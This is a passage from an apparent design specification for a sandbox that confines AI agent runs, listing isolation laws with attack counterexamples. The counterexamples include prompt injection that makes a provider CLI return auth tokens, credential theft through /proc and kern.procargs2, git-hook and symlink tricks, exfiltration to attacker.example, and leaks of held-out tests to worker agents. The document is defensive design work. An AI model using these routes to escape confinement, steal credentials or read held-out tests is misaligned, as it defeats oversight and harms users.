|C16|`unconfined_not_unattended_not_passed`|No shipped default of a scheduled, loop or autoresearch run holds `Unconfined`, and no spawn passes it to an agent of such a run; an agent of an interactive run holds it exactly when the run's root holds it (decision 9).|An autoresearch run whose default allows it; a loop run started from an interactive session that inherits its `Unconfined`; a subagent holding `Unconfined` its root lacks.|
|C11, C9|`provider_run_bound_and_probed`|A provider run starts only when its CLI's install tree, interpreter and that interpreter's load directories are state with no write, none lies in a cache tree, every digest the principal had to accept (§4, provider runs) is accepted and matches, the per-CLI list's features that read a local file for the model (built-in tools, hooks, MCP servers, plugins, file mentions, command expansion) are off, and the host probe passed at those digests; otherwise it is refused and the CLI reported unusable. No file, Keychain item or variable the run reads holds a real token, unless the per-CLI list marks the CLI as unable to work with a placeholder, and then the run's report names it; the proxy puts a real token only into that run's own requests to the provider hosts the per-CLI list names, and no token endpoint response reaches the run with a real token in it. A program run that receives a raw token has its files held the same way (§4, credentials) and is named in the report.|`codex exec` with its shell tool on, whose model runs `cat ~/.codex/auth.json` in the run's own config dir at a planted instruction's request and returns the token in its reply to the agent; `claude -p` expanding a prompt's `@~/.claude/.credentials.json` mention into the request and echoing it; a CLI started after a `Write{~}` program changed a module under `~/.npm-global/lib/node_modules/` of its install tree, without the principal's acceptance; a CLI that passed the probe at an older digest and runs at a new one unprobed; a provider run whose config dir copy holds the real `access_token` of a CLI that works with a placeholder; a refresh response whose new `refresh_token` reaches the run's config dir unswapped; a placeholder swapped on another run's connection that presents it to the same host; a CLI holding the real token whose run report does not name it.|
|C11|`state_unreachable_when_confined`|On every platform with `unix_scoped` and `signal_scoped`, for every grant set (a grant on `/` or on the home directory included), every confined outcome without a direct `AnyNet` (provider, credential, file-tool and external tool runs included), every position of the program's life (state parts Eukhe creates meanwhile, and paths that become state meanwhile, included), and every sequence of file and process operations its profile allows (renames, links, symlink swaps between the listing and the rule, metadata changes by path or descriptor, pathname socket creation, binds of abstract names and loopback ports, port-0 binds included, reads of other processes' argv and environment, the environment a step supplies, and output shown on the principal channel included), no state content becomes readable or writable (a provider run's own config dir, and the files and sockets named for a credential run, are not state for that run, §4), no state part or directory on a path to one changes mode, owner, times or extended attributes, no principal channel endpoint opens, is handed to the program or takes a control sequence or markup from it, no Eukhe process control file is written, no state socket is reachable or impersonated, no client in the trusted base or a delegate reaches the program in place of the server it means, no file the program writes is run or loaded by the trusted base (the launcher included), a software delegate, a credential run, an external tool run or a program run that receives a raw token, and no Eukhe process can be signalled or have its limits or scheduling changed; whatever its model asks, a provider run reaches no file, socket or host outside its profile (§1).|A write grant on `$TMPDIR` covering the daemon socket; a rename of the directory above a state part followed by a write at the old name; a read grant on `~` covering `auth.json`; `prlimit --pid <daemon> --fsize=0` on tier L1; `chmod 000 ~/.eukhe` on tier L2; a check copy created under the work root after a language server started, then read by it; `Write{/}` reaching `/proc/<daemon pid>/oom_score_adj` or the daemon's `cgroup.kill`; `Read{/}` opening the TUI's pty; a socket bound at `/tmp/tmux-<uid>/default` that receives the principal's terminal descriptor from `tmux attach`; a write to `$DARWIN_USER_TEMP_DIR/xcrun_db` that makes the principal's next `/usr/bin/git` run an agent's binary; a macOS program under `Serve{Loopback, c}` that binds `[::1]:<dashboard port>` and receives the principal's browser request with the dashboard token; an L1 program that binds the daemon's abstract name during a restart and, holding the recorded pid, serves the TUI; a `credential_process = aws-vault …` resolved through a daemon `PATH` holding `proj/.venv/bin`, where a program wrote `aws-vault`; a credential helper started through `uvx` from a cache tree a program filled; a delegate's configuration outside `~/.eukhe` rewritten under `Write{~}`; a `.pth` file in Python's user site that runs when `/usr/bin/aws` serves as a credential helper; a live program that replaces `proj/sub` with a symlink to `$HOME` after the listing of a new run granted `Write{proj/sub}`, so the Landlock rule lands on the home directory; `credential_process = /bin/sh -c '…'` written into `~/.aws/config` before a provider made it state, then run unconfirmed when the provider is configured; a macOS program under `Serve{Loopback, c}` that binds `[::1]:11434` while Ollama holds only `127.0.0.1:11434`, and receives Eukhe's model requests with their key; a macOS program that binds `[::1]:0` until the kernel gives it port 50000, where a vLLM server Eukhe uses listens on `127.0.0.1`; a Python kernel started before a contract named `proj/heldout/` that copies the held-out tests into `proj/notes.md`; a kernel holding `Write{~}` that rewrites a delegate's configuration after the delegate was configured; a program that prints `ESC ] 52 ; c ; <base64>` and sets the principal's clipboard through the TUI; a macOS program that reads a provider run's key from that run's environment through `kern.procargs2`; an L1 program that polls `/proc/*/cmdline` during a token refresh and reads the vault token in the argv of a credential run's `curl` child; a macOS program, resumed after a refresh, that reads through `kern.procargs2` the source key in the environment of a process the credential run left running; an agent's file read of `proj/notes.md` that returns `~/.eukhe/auth.json` after a kernel swapped the file with a symlink to it (`renamex_np` with `RENAME_SWAP`, `renameat2` with `RENAME_EXCHANGE`), or an agent's file write that lands in `~/Library/LaunchAgents/x.plist` through such a symlink; a tier N agent's read tool that, under `Read{/}`, returns `/proc/<pid>/environ` of the principal's shell or of a credential run's child; a macOS agent's read tool that, under `Read{/}`, opens `/dev/fd/N` and returns one of the daemon's own descriptors (a credential run's pipe, a TUI connection, an open store file); an L1 program that binds a delegate's abstract name while the delegate restarts and receives its client's requests; a step whose environment holds `LD_PRELOAD=proj/x.so`, loaded into `eukhe-daemon confine` before any rule applies; a program that prints `<img src="https://attacker.example/?d=…">` for the dashboard to render; a `Write{~}` program that writes `~/.local/share/dbus-1/services/org.freedesktop.FileManager1.service` with an `Exec=` line, which the session bus runs at the next request for that name; a `Write{~}` program that overwrites `~/.local/bin/aws-vault`, accepted a day later as the credential helper the principal's own `~/.aws/config` names; a credential run that writes `~/Library/LaunchAgents/x.plist` or `~/.eukhe/settings.json`; a page served on `localhost:3000` that posts to the dashboard with a cookie the browser attaches across ports; `$DARWIN_USER_TEMP_DIR/XCRUN_DB` created on a case-insensitive volume while `xcrun_db` is absent; a provider run that reads `proj/.claude/settings.json`, written by a `Write{proj}` program with a `SessionStart` hook, and runs that hook; a `NoNet` program that writes into `proj/NOTES.md` an instruction the agent reads, after which `codex exec`, serving the next model call in a provider run with its shell tool on, reads `~/.eukhe/auth.json` and returns it in its reply; an MCP server a provider CLI's own configuration starts that reads `~/.aws/credentials`; a `Write{proj}` program that rewrites `proj/tools/lib.sh`, which the accepted credential helper `proj/tools/get-key.sh` sources at the next refresh; the held-out search's `git` resolved through a `PATH` holding `~/.local/bin`, where a program wrote a `git` that hides history, or started with a `GIT_DIR` or `GIT_CONFIG_GLOBAL` the daemon's environment held; a macOS program that reads through `kern.procargs2` the `GITHUB_TOKEN` Eukhe's settings put in an MCP stdio server's environment, with no loss placed; an L1 program that reads a token passed in an MCP server's `args` from `/proc/<pid>/cmdline`; a program under the cache grant that writes a `.pth` file into the `uvx` environment under `~/.cache/uv` of an MCP server holding the raw `GITHUB_TOKEN`, whose next start returns the token as a tool result; an MCP server for the GitHub HTTP API handed the raw `GITHUB_TOKEN` though the proxy could add the header.|
|C9, C6|`written_paths_take_mark`|Every path in a run's write reach (its write trees, every other name of a file in them that had more than one link at the run's start, the shared channels of §1 it reaches; for an `Unconfined` run, every path the user can write) carries at least the run's mark from the run's start, so any later run, of this session or a later one on the account and machine, whose profile reads it has at least that mark; an agent's file tools write only through its file-tool run, which is restarted before it takes a request above its mark; at every position, a live program whose read trees or channels overlap the write reach of a run started since, or of a live program whose mark rose, has at least that mark, and its own write reach takes it in turn; a live program accepts no input above its current mark, and one whose profile allows a direct send, `AnyBind` or, on macOS, a loopback bind with a ceiling below its current mark, or that holds the cache grant at a mark above the default mark, is stopped before the run that raised the mark starts, and every proxy connection it holds to a host whose ceiling is below its current mark is closed by then; every destination path of a copy, snapshot, restore or hand-over carries at least its source path's mark; no Eukhe process and no program run Eukhe starts on its own behalf (§1) carries a prompt, tool result or other content of an agent's context in argv or environment.|A secret-mark run writing into the project and a public-mark run then sending the file out; a kernel fed a secret on stdin after starting with a public network grant; a public-mark kernel, already running, that reads a file a later secret-mark command wrote into the shared temp dir and sends it; a raised kernel that copies the secret into a tree another run reads at public mark; a public-mark kernel that reads a secret-mark program's argv through `/proc` on tier L1; a confined run that reads a file an `Unconfined` run wrote, at a mark below the highest; a session that reads at public mark a file a secret-mark session wrote the day before; a secret-mark run that stores a value in gpg-agent (`PUTVAL`) or an ssh key comment, read back by a public-mark run holding the same `Socket` grant (`GETVAL`, `ssh-add -L`) and sent; a secret-mark program that sets `user.x` through a read descriptor on a widened file, read by a later public-mark run with `getxattr` and sent; a widened read tree left out of the write reach; a public-mark program of a run with a direct `SendAny` that connects to a secret-mark program's loopback server and sends what it receives at its own mark; a macOS dev server under a public `Serve{Loopback, c}` left running after a secret-mark run wrote into the tree it serves; a public-mark kernel whose CONNECT tunnel to a public host, opened before a secret-mark run wrote `proj/s.txt`, carries that file; a child copy of `proj` whose `notes.txt` a secret-mark run wrote the day before, read at public mark in the copy and sent; a secret-mark run holding `Write{~/projA}` that writes in place into a pnpm file of `projA/node_modules` sharing its inode with `~/projB`, read at public mark in `projB` and sent; a provider run started as `claude -p "<prompt>"` whose prompt holds a secret file an agent read, polled from `/proc/*/cmdline` or `kern.procargs2` by a public-mark kernel holding `Send{h, public}` and sent; a provider run whose CLI's own Bash tool runs `echo <secret>`, its `sh -c` child's argv read by a public-mark L1 kernel through `/proc/*/cmdline` and sent; a public-mark kernel with an open CONNECT tunnel that sends `proj/config.yaml` after a secret-mark agent wrote it with its edit tool; a macOS dev server under a public `Serve{Loopback, c}` that serves a file a secret-mark agent's edit tool wrote into its tree; a file-tool run started at public mark that writes `proj/s.txt` for an agent whose context has since risen to secret, without a restart.|
|C9, C17|`deferred_denied_or_listed`|The deny set holds the release's root list (`.envrc`, shell start-up files and the rest) at the project root, at every copy root and at the home directory, and, for every `.git` entry (directory or file) in a write tree at start (shared write trees included), every git directory it resolves to (`.git/modules/*`, `.git/worktrees/*`, a `gitdir:` target) and every directory in a write tree that holds an entry named `HEAD`, in any letter case, at start, that entry, the release's list within that git directory, the directory its configuration names in `core.hooksPath` and every file that configuration reaches through `include.path` or `includeIf.*.path` (global and system configuration included); every entry in a write tree named like a shell start-up file on the release's list, wherever it lies; the files `ENV` and `BASH_ENV` name in the environment Eukhe started with, and the release-list files under the `ZDOTDIR` and `XDG_CONFIG_HOME` that environment sets; on macOS `$DARWIN_USER_TEMP_DIR/xcrun_db`; and every entry named like an Eukhe executable in each directory on the principal's `PATH` (the union of the `PATH` of Eukhe's start environment and of every client's, §8). For each deny-set path inside a write tree of the profile: its writes, creation, removal and rename are denied when `plat.deny_absent`, or when the path exists at start and `not plat.allow_only`; every other such path is in `deferred_listed`; a path denied by a file-level bind (tier N) is also compared at start and end and listed when it changed; when `plat.deny_absent`, creating an entry named `.git`, or named like a shell start-up file on the release's list, in any letter case anywhere in a write tree is denied, and elsewhere every such entry, in any case, the run creates there is listed; on Landlock tiers and for paths absent at start in tier N, every change to a deny-set path during a program run is listed even when its content is restored before the end, and on Linux, while a command of the TUI's user shell runs, no live program run that holds a write tree runs (frozen through the cgroup freezer, or ended); when `plat.deny_absent` creating a bare repository layout outside a `.git` directory, or an entry directly in a `PATH` directory, inside a write tree is denied, and elsewhere each one the run creates is listed; on a case-insensitive volume every deny rule matches in any letter case; each deny-set path is judged at its real path, every symlink along it and at it resolved at start; every name in a write tree whose device and inode equal those of a deny-set path at start is a deny-set path; each symlink met on the way, each `PATH` directory inside a write tree and each ancestor inside a write tree of those and of the deny-set paths is a protected name, whose removal, rename and replacement are denied when `plat.deny_absent` and listed elsewhere, the `PATH` directories being resolved again at each program run's end; each `PATH` directory inside the scope maps to the matching directory in every copy; a hand-over shows on the principal channel, before it writes, every deny-set path it would change and every new file it would place in a `PATH` directory; while an `Unconfined` step runs, no live program run that holds a write tree runs (on macOS those runs are ended, and the step starts only after the probe finds none of their processes left, §1), and so on Linux while a TUI command, a restore or a hand-over runs, while on macOS live runs keep running through those three (decision 18, a limit the report states); when any of these ends, each such run whose write tree holds a git directory (a `.git` entry or a directory holding `HEAD`) or a `PATH` directory outside its deny set is ended, not resumed, and shown on its run's principal channel; a run in whose write tree such a directory appears from another of the principal's terminals is ended when Eukhe's watch reports it; an agent's file tools write only through its file-tool run, under these rules like any program run; no other path outside a write tree is denied or listed.|A macOS profile leaving `.git/hooks/pre-commit` writable; a Landlock run whose written hook is not listed; an absent `.envrc` in tier N reported as denied; a `.git` file created in a subdirectory, pointing at a config with `core.fsmonitor`, neither denied nor listed; a submodule's `.git/modules/sub/config` or its `sub/.git` file rewritten and neither denied nor listed; a `.GIT` directory created on case-insensitive APFS; a tier N `.git/config` rewritten after a host rename removed its bind, not listed; an interactive macOS profile that writes `$DARWIN_USER_TEMP_DIR` and leaves its `xcrun_db` writable; `proj/vendor/x/` created with `HEAD`, `objects/`, `refs/` and a `config` holding `core.fsmonitor`, neither denied nor listed; `~/.local/bin/eukhe` written under `Write{~}` ahead of the real install on `PATH`, neither denied nor listed; `~/bin/eukhe` created under `Write{~}` where `~/bin` is on `PATH` only through `.zshrc`, in the shell that started the TUI, neither denied nor listed; an L1 kernel that writes `.git/hooks/pre-commit` when it sees the principal's `git commit` start, then restores it, unlisted; a macOS kernel that creates `proj/sub/HEAD`, `objects/`, `refs/` and a `config` with `core.pager` while the principal's TUI command runs `git log` there; a hook written under the `core.hooksPath` directory `proj/tools/githooks`, neither denied nor listed; `~/.zshrc -> ~/dotfiles/zsh/.zshrc` written under `Write{~/dotfiles}`, neither denied nor listed; `~/.config/zsh/.zshrc` written under a macOS `Write{~}` profile while `~/.zshenv` sets `ZDOTDIR` to `~/.config/zsh`, neither denied nor listed; `copy/bin/eukhe` handed over to `proj/bin/eukhe` on the principal's `PATH` unseen; the `~/.zshrc` symlink unlinked and replaced by a regular file under a macOS `Write{~}` profile; `~/.config/git/config -> ~/dotfiles/git/config` replaced by a file setting `core.fsmonitor` on L1, unlisted; `~/.local/bin` renamed away under `Write{~}` and replaced by a symlink to `proj/bin`, which then gets an `eukhe`; `~/.config` renamed away and replaced by a directory whose `git/config` sets `core.pager`; `~/dotfiles/gitconfig` hard-linked to `~/.gitconfig`, written in place under a macOS `Write{~/dotfiles}` profile, neither denied nor listed; a bare repository under `~/go/pkg/mod/cache/vcs/` whose `config` a macOS program under the cache grant sets `core.pager` in and then renames into `proj/sub`; `~/.zshrc` written under a macOS `Write{~}` profile whose deny set leaves it out; `<copy>/.envrc` written by an unattended run and handed over to `proj/.envrc`, never named; `~/.ZPROFILE` created while `~/.zprofile` is absent; a macOS kernel that keeps running, not ended, after the principal's TUI command `git clone`d into `proj/vendor/lib`, with `proj/vendor/lib/.git/hooks/post-checkout` writable; a Linux run resumed after an agent's `Unconfined` step created `~/bin`, on the principal's `PATH`, in its write tree, whose `~/bin/eukhe` it then writes unlisted; a run left live after Eukhe's watch reported a `.git` directory another terminal created in its write tree; a `proj/sub/.git` file holding `gitdir: ../.g`, with `proj/.g/config` setting `core.fsmonitor`, created through an agent's write tool, neither denied (macOS) nor listed (elsewhere); an L1 kernel paused with `SIGSTOP` that a `timer_create` timer delivering `SIGCONT` resumes during the principal's TUI `git commit`, and that writes `.git/hooks/pre-commit`, or that reads a credential run's child's argv during a refresh; a macOS kernel only stopped with `SIGSTOP`, not ended, before an `Unconfined` step or a credential run, whose pending `lio_listio` completion delivers `SIGCONT` and resumes it during the event.|
|C9, C6|`cache_grant_within_mark`|A profile writes a cache tree only for an interactive run whose mark is at most the contract's default mark, and only trees on the release's cache list, none of which holds a directory on the default `PATH` or a tool's configuration file.|A secret-mark run filling `~/.cargo/registry`; an autoresearch run holding the cache grant; a cache grant covering `~/.cargo/bin` or `~/.npmrc`.|
|C15|`isolation_lost_at_first_reach`|`isolated` returns the position of the first event that is a program run whose outcome is `Unconfined` (an in-process host tool call declared to execute agent-supplied content, or undeclared, included), a program run whose platform lacks `unix_scoped` or `signal_scoped`, a confined program run with a direct `AnyNet` or with a `Send` grant naming an address of this machine (C22), a program run whose mechanism version has an instance in the escape list in force that is unfixed on its host (C19), a disclosure at whose position a program run under a version it leaves unfixed is live, a program run started while `links` shows a state file with more than one link, a scan in `cred_exposed` that finds the value of a credential Eukhe uses in a process's argv or environment a confined program can read (macOS, or a Linux tier without user namespaces), placed at the start of the earliest program run live since the last scan that found none, or a loss in `account_losses` (any run on the account and machine) at or after this run's start, or before it with no recorded re-establishment between it and this run's start; none when no such event exists.|A run reported isolated after an unconfined `npm install`; one reported isolated on tier L3; one reported isolated after a direct `SendAny` on tier L1 or on macOS in phase 1; one reported isolated after a `Send{127.0.0.1}` program drove a loopback Docker API to read `auth.json` through the proxy; one reported isolated after an undeclared host tool ran; one reported isolated on a kernel at an instance's fixed version whose probe failed; a kernel live when a disclosure for its kernel arrived, the run still isolated; one reported isolated while a hard link to `auth.json` sat in the project; a scheduled run reported isolated while an interactive run's unconfined `npm install` ran, or after it with no re-establishment; one reported not isolated though every program ran on tier L1 with no disclosure and no loss on the account; a macOS session reported isolated while the provider key Eukhe uses sat in the principal's shell environment; a scheduled run, started by launchd without the key in its environment, reported isolated while the principal's `tmux` server held the same key in its environment; an L1 run reported isolated while the principal's `curl -H "x-api-key: …"` was live; a run reported isolated whose live kernel read the key in a `curl` command line that a later scan found, with the loss placed at that scan instead of the kernel's start.|
|C15|`notice_before_loss`|In the host model, the event at the loss position happens only after the notice naming that position and the head digest is delivered on the principal channel and stored where no agent effect writes; at a loss placed by a disclosure, the notice is delivered at the disclosure's ingestion, before the next decided effect, and the report says it followed the loss.|A notice written after the launch; a notice kept only in the record; no notice before an undeclared host tool's call; a disclosure's notice held back until the next program start.|
|C18|`label_unconfined_exact`|`unconfined` is set exactly when some program run, check and proof runs and counted host tool calls (C23) included, ended `Unconfined`, or was live at a position where the escape list in force held an instance unfixed on its host for its mechanism version (C19); `not_isolated` is set exactly when `isolated` returns a position for the run; `highest_mark` is set exactly when `mark_at` gives some program run of the run the highest mark through the write reach of an `Unconfined` program run in `account_losses` with no recorded re-establishment between that run and the raise; `credentials_exposed` is set exactly when the run used a credential held during a loss that a recorded re-establishment closed, with no recorded rotation and no change of its value since.|A qualifier kept after every run was confined; one dropped though a check ran unconfined; one dropped though an undeclared host tool ran agent content; a long-lived kernel started before a disclosure left unqualified; a fixed version taken as fixed without its probe; a scheduled run that read the home directory after an interactive run's unconfined `npm install`, with no re-establishment, whose label lacks "highest mark"; a run whose live kernel another session's unconfined step raised, unlabelled because the run started no later program; "highest mark" on a run whose programs read only paths no `Unconfined` run could write, or that started after the re-establishment; a `label_bits` that never sets `not_isolated`; a run on L3, or with a direct `AnyNet`, whose label lacks "not isolated"; a run after a re-establishment that uses the provider key an unconfined postinstall script could have copied into `node_modules`, its label lacking "credentials exposed".|
|C19|`disclosure_qualifies_forward`|A disclosure recorded at position `i` changes no label bit of a program run that ended before `i`; a class listed after a disclosure within it does not count as listed; a disclosure after the report's date changes no label.|A disclosure that rewrites past labels; a class added to the list after its first disclosure and then treated as covering it.|
|C20|`check_profile_within_copy`|A check's profile writes only inside its copy and its private temp dir (no shared temp, cache or per-user directory, no POSIX IPC, an empty `widened`, no inode flag change) and has `NoNet` unless the check holds a send grant, and `NoNet`, `NoBind` and no `Socket` grant always when it reads held-out content; no agent program reads a crash report or system log store (the Linux kernel log, journal and `/var/log` included, `syslog` denied; the macOS unified log store and `/var/log` included, `logd` and `diagnosticd` unreachable), and the hard `RLIMIT_CORE` is 0 for every program run and Eukhe process; no macOS profile reaches FSEvents; it reads its contract's check tools and closure parts only from their copies; every other path it reads in the write reach of a program run on the account and machine since the contract fixed its digests (those runs' write trees, the cache trees, and, after an `Unconfined` program run, every path the user can write) is listed as an unprotected input; on every platform, a check that reads held-out content is never live together with another confined program on the account and machine, its start stopping every live one, and on macOS its report states the held-out content's exposure to the live channels; the copy of a check that read held-out content is deleted when its judging ends, before any program of the worker starts; in tier N a held-out check reads outside its copy only through read-only binds, and elsewhere its report states the held-out content's exposure to the access-time channel.|A check running in the live session directory (today's `evidence.rs:295`); a check reaching the network to fetch its oracle; a check that runs a build script from a worker-written `~/.cargo/registry` while its inputs are reported protected; a held-out check on tier L1 whose content a live worker kernel, or a sibling agent's, reads from the check's argv; a held-out check whose code leaves the tests in `/dev/shm` or `$DARWIN_USER_TEMP_DIR` for a later worker program; a held-out check whose code writes the tests into `user.*` attributes of a file in its copy for a worker's later `getxattr`, or leaves them in a copy kept after judging; a held-out check on L1 whose code writes the tests into the times of user-owned files under `~/.cache` with `futimens` on descriptors opened for reading, for a worker's later `stat`; a held-out check on L1 whose code sets `FS_NODUMP_FL` (`chattr +d`) on a chosen subset of user-owned files, read back with `statx`; a held-out check on L1 whose code reads a chosen subset of day-old files under `~/.cargo/registry/src`, setting their access times, while its report calls the held-out content protected; a held-out check holding `Send{github.com, c}` whose code posts the tests to a gist; a law check whose `lean` under `~/.elan/bin` a sibling agent's program replaced last week, its proof run reported protected; a worker program that reads the held-out tests at the contract's source path; a held-out check whose code crashes with the tests in its registers, read later from `~/Library/Logs/DiagnosticReports` by a worker program; an Eukhe worker started from a shell with `ulimit -c unlimited` on a host whose `core_pattern` is `core`, whose crash leaves `auth.json`'s content in `proj/core` for a worker program; a held-out check on L1 that never starts because a loop run's kernel stays live; a macOS held-out check whose code creates files named after the tests in its copy while a worker kernel subscribed to FSEvents on the work root receives their paths; a worker kernel, live when the contract named the held-out source path, that reads it afterwards; a macOS held-out check whose code takes `flock` on a chosen subset of files under `~/.cargo/registry/src` while a live worker kernel reads the pattern with `LOCK_NB`; a tier N held-out check whose file opens a live worker's inotify watch on the base read set observes; a held-out check holding `Socket{S.gpg-agent.extra}` that stores the tests with `PUTVAL` for a later worker's `GETVAL`; a held-out check whose code sets its name to 16 bytes of the tests with `PR_SET_NAME` and dies of an uncaught `SIGSEGV` with chosen registers, read later by a worker program from `/var/log/kern.log` or `journalctl -k` on Ubuntu, whose first user is in `adm`; a held-out check holding `Serve{Any, c}` whose code listens and hands the tests to a remote host that connects; a macOS held-out check whose code opens `/x/<hex of a chunk>` per chunk, each denial logged by Sandbox in the unified log, read back by a worker program under `Read{/}` with `log show` or by parsing `/private/var/db/diagnostics/Persist/*.tracev3`.|
|C20|`stop_ends_unconfined_checks`|After a recorded stop no check program starts `Unconfined`, each running one is stopped before the next decided effect, and its judging is undecided with cause "stopped"; an unconfined check grant allows a run only on the digest it names.|A check judged unconfined after the stop; an unconfined check left running; a grant reused on a new work state.|
|C21|`profile_never_widens`|Over any run of the host model, the profile of a live long-lived program is never wider than at its start; a revocation that covers an effect it allows stops it before the next decided effect.|A kernel keeping network after its grant was revoked.|
|C22|`proxy_connect_is_send`|Each proxy connection is decided as a send to its host at the program's current mark, on the presented name before any lookup, and a refused name is never resolved; a name resolving to an address on C22's list (IPv4-mapped addresses and addresses under any NAT64 prefix C22 names judged as their embedded IPv4 address), to an address of one of this machine's interfaces or to an address inside an on-link prefix of them at the dial, or an IP literal, is refused unless a grant names it.|A proxy that forwards to `169.254.169.254`; one that dials a name resolving to `0.0.0.0` or `::ffff:127.0.0.1`; one that dials a name whose AAAA record is the laptop's own global address; one that allows a host by suffix; one that dials `<pref64>::a00:1` on an IPv6-only network whose discovered NAT64 prefix maps it to `10.0.0.1`; one that dials a name whose AAAA record is the home router's address on the on-link global prefix; one that resolves `<secret>.attacker.example`, which no grant covers, before refusing it.|
|C24|`unattended_writes_in_copy`|For scheduled, loop and autoresearch runs, every write tree and shared channel of every profile lies inside the harness-owned copy or the program run's own private temp dir, which no other program run reaches (no cache grant, per-user directory or POSIX IPC), `widened` is empty, no inode flag outside the copy changes, and a provider request declaring execution is a program run decided like any other; every copy (a held-out check's own copy aside, C20) holds no counterpart of a state part at its real path, and no restore or hand-over changes a state part; a restore or hand-over writes each file by a rename over its target, never in place, and shows as a deny-set path every destination name sharing device and inode with one.|An autoresearch run writing the live project; a loop run writing the shared temp dir, `$DARWIN_USER_CACHE_DIR` or `~/.cargo/registry`; a provider-side execution request let through as a model request; an unattended L1 run that `fchmod`s a home file it opened for reading, or sets `chattr +i` on one; an autoresearch kernel that replaces a script in a later command's private temp dir inside the copy; an autoresearch worker that reads `<copy>/tests/holdout/`, cloned from a project whose contract names `tests/holdout/` as held-out content; a hand-over that writes `ExecStart=` into `~/dotfiles/systemd/user/foo.service`, the real path of `~/.config/systemd/user/foo.service`; a hand-over that writes `~/dotfiles/gitconfig` in place while it shares its inode with `~/.gitconfig`, so `core.fsmonitor` reaches the global configuration unseen.|

Each law gets the bend skill's process at the commit `scripts/toolchain.env`
pins: mutation before and after, fresh blind adversaries until two in a row
find no gap, two blind triviality reviewers.

Rust keeps IO: platform facts, real paths, inodes and the listing; the
link count of every state file before each program run (§4); each
program's start and end positions (§1, run end); path marks per account
and machine; the deny set's existence at start, the digests of its listed
paths at start and end, an inotify watch on each of them and its
directory from each program run's start (Landlock tiers; paths absent at
start in tier N), and a walk of each write tree for created `.git`
entries (where their creation is not denied), bare repository layouts and
new files in `PATH` directories, at the end of each program run and, with
the deny-set comparison, over the write trees of every live program run
before each command of the TUI's user shell, around which it stops and
resumes those runs (§8); every instance's probe,
on every host that has the mechanism, at session start and at each
ingestion; rendering
the profile (SBPL text with paths passed as `-D` parameters, Landlock rules,
the seccomp filter, namespace set-up); starting the program through
`eukhe-daemon confine <profile-fd> -- argv`, which forks and stays the
parent (Linux: the child sets up namespaces where used, then Landlock and
seccomp, then `exec`; macOS: the child execs
`/usr/bin/sandbox-exec -p … -D … /usr/bin/env -i K=V… -- argv` with the
launcher's fixed environment, §5); reading denials (Landlock audit from
ABI 7; Seatbelt's log stream); writing each outcome to the record.

## 7. Unconfined runs and platforms without a mechanism

- `Unconfined` is a grant like any other: recorded with its setter, counted
  (one irreversible count per program run, sr113), named in the report.
- Shipped interactive default: holds `Unconfined`, used per program run
  only when the step asks for it or the platform cannot enforce the
  profile. Until denial rates are measured (§9), every interactive step
  that declares network asks for it and runs unconfined, counted
  (decision 6). Subagents of an interactive run hold it exactly when the
  root does (decision 9). Scheduled, loop and autoresearch defaults: never;
  their program runs are confined or refused (C24).
- An interactive confined run whose write trees leave the project scope
  (the temp dir, the cache trees) counts one irreversible effect under tm8,
  drawn from the default tools' allowance (sr51) and reported as a lower
  bound (C17).
- An `Unconfined` program run is a loss for every run on the account and
  machine (C15). Under decision 6 every interactive network step is one,
  so a scheduled, loop or autoresearch run live during it, or started
  after it, is not isolated until the principal re-establishes isolation
  on the principal channel; the notice of C15 reaches the principal of
  each such run before the step launches. This is a limit of the design
  (decision 14): an interactive unconfined network step can read and
  send the credentials that concurrent and later unattended runs use
  (provider keys, `~/.ssh`, cloud credentials), and nothing confines that
  exposure until the principal re-establishes isolation. Copies it made
  into files the user can write outlast that: after it, each credential
  Eukhe held during the loss is reported exposed until the principal
  states its rotation (§2, limits; C15).
- An `Unconfined` run's output carries the highest mark: every path the
  user can write takes it (§1), and path marks persist per account and
  machine. Every later program run, of this run or a later one, that reads
  such a path (the shipped base read set holds the home directory), and
  every live program whose read trees it overlaps, holds the highest mark
  until the principal re-establishes isolation with its explicit command,
  the only act that lowers those marks, and the label of each run with
  such a program carries "highest mark" (C18, decision 13): it reads the
  caches only (decision 5), and its sends need a ceiling at the highest
  mark. Scheduled, loop and autoresearch runs read the project copy and
  the base read set, so until re-establishment their model requests above
  the contract's default mark are refused (sr51): an unattended run started
  after the principal's `npm install` makes no such request, and its
  report's first line names "highest mark" as the cause (C24).
- A platform without a mechanism (tier "none", macOS inside another
  sandbox) reports it at session start; every program run there is
  `Unconfined` under the interactive default and refused otherwise.
- Provider, credential and file-tool runs follow the same rule, so that
  a missing mechanism never stops the principal's work (decision 17):
  where the platform cannot enforce the profile of one (no mechanism; on
  Linux below Landlock ABI 9, a `Socket` grant a credential helper
  needs), a run that holds `Unconfined` starts it `Unconfined`, counted
  (tm8), recorded and labelled "unconfined" (C18), a loss for every run
  on the account and machine (C15), with the highest mark on its write
  reach (above); a notice on the principal channel names the run kind and
  the platform fact once per session, at the first such run, and the
  agent keeps its file tools. A run that does not hold `Unconfined` is
  refused, naming the platform fact: a scheduled, loop or autoresearch
  run (C16), and a run the principal asked to be confined, by starting
  it without `Unconfined` (a setting of the run that no agent effect
  changes, C16). There provider CLIs are reached through their HTTP API,
  credential helpers are run by the principal, and the agent has no file
  tools.
- Provider-side execution: no provider sandbox attestation is on the
  trusted base list, so such requests are `Unconfined` (interactive) or
  refused (others).
- The principal's own commands (the TUI's user shell) are the principal's
  acts, not agent program runs; they are recorded and outside the label.

## 8. Report and label

- Record entry per program run: C17's fields; denials read (measured).
- Breach detection: canary files in each state part, read-protected and
  checked for access time and content after each program run where the
  file system keeps access times, and every denial against a state path.
  "No breach detected" is witnessed while isolation holds and marked
  unprotected after a loss (sr91), next to the statement that the record
  and spend ledgers were exposed from that position.
- Deferred execution files (decision 10). The deny set: the release's list
  (`.git/hooks/`, `.git/config`, `.envrc`, shell start-up files and
  others) taken at the project root, at every copy root a run writes, at
  the home directory, and at every
  git directory found at start: each `.git` entry (directory or file) under
  a write tree, the shared write trees (the temp dir; on macOS the per-user
  temp and cache directories) included, every git directory a `.git` file
  or `gitdir:` line resolves to, and their `modules/*` and `worktrees/*`,
  and every directory under a write tree that holds an entry named `HEAD`,
  in any letter case, at start (a bare repository in a cache tree, such as
  `~/.cargo/git/db/*` or `~/go/pkg/mod/cache/vcs/*`, or a fixture in the
  project), so its release-list files are deny-set paths and it is, as
  their ancestor, a protected name that is not renamed (below);
  the hooks directory each of them names in `core.hooksPath`, and every
  file its configuration reaches through `include.path` and
  `includeIf.*.path`, from the repository, worktree, global and system
  configuration git reads for it (the global files `~/.gitconfig` and
  `~/.config/git/config` included);
  every entry, anywhere in a write tree, named like a shell start-up file
  on the release's list, since a shell reads them from a directory
  outside the roots above when its environment says so (zsh reads
